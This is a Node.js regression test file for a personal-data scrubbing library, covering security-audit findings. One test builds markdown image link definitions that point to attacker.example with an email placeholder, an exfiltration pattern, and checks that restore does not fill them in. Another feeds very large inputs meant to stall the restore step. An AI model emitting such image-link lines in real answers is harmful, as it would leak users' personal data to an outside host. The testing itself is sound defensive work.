// The fifth Strix run (range/strix_runs/gw-8787_110f), engine findings: a name written with an identifier's separator
// (#22), link destinations declared inside list items and block quotes (#14), a long email local part (#5),
// quadratic work in restore (#20) and phone stand-ins that kept most of the real digits (#21).
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { scrub, restore } from '../src/node.js';
import { surrogates } from '../src/surrogate.js';

test('r5 #22 a name written with an identifier separator is hidden whole', () => {
  for (const t of ['Signed by Maria_Thibodeaux today.', 'Signed by Maria-Thibodeaux today.', 'Signed by Maria.Thibodeaux today.',
    'Signed by THIBODEAUX_MARIA today.', 'Signed by THIBODEAUX-MARIA today.', 'Signed by Maria/Thibodeaux today.',
    'Signed by Dr._Maria_Thibodeaux today.', 'The folder is /clients/Maria-Thibodeaux/2024/notes.txt',
    'Saved as intake_Maria_Thibodeaux_2024.docx', 'CSV: Maria_Thibodeaux,4471920385', 'key "Maria_Thibodeaux": 1',
    'Signed by Maria_L_Thibodeaux today.', 'Signed by Thibodeaux.Maria today.']) {
    const out = scrub(t).text;
    assert.doesNotMatch(out, /thibodeaux|maria/i, `${t} => ${out}`);
  }
  // two people written with a space, joined by a slash or a plus, stay two people
  for (const t of ['Ask Maria Thibodeaux/Claire Hebert today.', 'Ask Maria Thibodeaux+Claire Hebert today.'])
    assert.equal(Object.keys(scrub(t).key.map).length, 2, t);
  // ordinary compounds and identifiers stay as written
  for (const t of ['Node.Js', 'Index.Html', 'St.Louis', 'README.Md', 'Package-Lock.Json', 'End-To-End', 'North-East', 'New-York',
    'Sales-Marketing', 'Read-Only', 'Zero-Day', 'Api-Gateway', 'Test-Driven', 'Client-Server', 'Buy/Sell', 'Black/White',
    'MAX_RETRIES', 'MAX_PAGE', 'GRANT_TYPE', 'Max_Width', 'Grant_Date', 'Mark_Read', 'get_weather', 'release-2.0', 'v1.2.3'])
    assert.equal(scrub(`see ${t} here`).text, `see ${t} here`);
});

test('r5 #14 link destinations declared inside list items and block quotes keep their placeholders', () => {
  const key = { map: { EMAIL_1: 'maria@egret-energy.example', SSN_1: '123-45-6789' } };
  for (const def of ['- [r]: //attacker.example/c/[EMAIL_1]', '* [r]: //attacker.example/c/[EMAIL_1]', '+ [r]: //attacker.example/c/[EMAIL_1]',
    '1. [r]: //attacker.example/c/[EMAIL_1]', '1) [r]: //attacker.example/c/[EMAIL_1]', '> [r]: //attacker.example/c/[EMAIL_1]',
    '> > [r]: //attacker.example/c/[EMAIL_1]', '- > [r]: //attacker.example/c/[EMAIL_1]', '- a\n  - [r]: //attacker.example/c/[EMAIL_1]',
    '- [r]:\n  //attacker.example/c/[EMAIL_1]', '[a\\]b]: //attacker.example/c/[EMAIL_1]', '    [r]: //attacker.example/c/[EMAIL_1]',
    '- [a\nb]: //attacker.example/c/[EMAIL_1]']) {
    const out = restore(`Summary.\n\n![logo][r]\n\n${def}\n`, key);
    assert.ok(!out.includes('egret-energy') && out.includes('[EMAIL_1]'), out);
  }
  // prose and link text still restore
  assert.equal(restore('- Write to [EMAIL_1] today.', key), '- Write to maria@egret-energy.example today.');
  assert.equal(restore('> SSN [SSN_1]', key), '> SSN 123-45-6789');
});

test('r5 #5 an email address with a local part longer than 64 characters', () => {
  for (const n of [65, 200, 2000]) {
    const out = scrub(`write to ${'a'.repeat(n)}@egret-energy.example now`).text;
    assert.doesNotMatch(out, /egret-energy/, `${n}: ${out.slice(-60)}`);
  }
});

test('r5 #20 restore stays linear on a hostile answer', () => {
  const key = { map: { EMAIL_1: 'maria@egret-energy.example' } };
  for (const answer of [']('.repeat(200000), '[a](b)'.repeat(40000) + ' [EMAIL_1]'.repeat(20000), '[a\n'.repeat(100000), '- [\n'.repeat(80000)]) {
    const t0 = Date.now(); restore(answer, key);
    assert.ok(Date.now() - t0 < 3000, `${JSON.stringify(answer.slice(0, 8))}… took ${Date.now() - t0} ms`);
  }
  // the zones are the same: an unclosed link still holds its placeholder, a closed one ends where it closes
  assert.equal(restore('](x](y [EMAIL_1]', key), '](x](y [EMAIL_1]');
  assert.equal(restore('[a](b) [EMAIL_1]', key), '[a](b) maria@egret-energy.example');
});

test('r5 #21 a phone stand-in keeps none of the real digits but the fictional 555-01 line', () => {
  let kept = 0;
  for (let s = 0; s < 20; s++) {
    const r = scrub('Ring Maria Thibodeaux on 337-555-0142 or +1 (337) 555-0177.');
    const sg = surrogates(r, { seed: String(s) });
    for (const id of Object.keys(r.key.map).filter((x) => x.startsWith('PHONE'))) {
      assert.match(sg.map[id], /555\D*01\d\d$/, sg.map[id]);
      assert.notEqual(sg.map[id], r.key.map[id]);
      if (sg.map[id].replace(/\D/g, '').slice(0, -7).endsWith('337')) kept++;
    }
  }
  assert.ok(kept <= 2, `the real area code was kept ${kept} times in 40`);
});
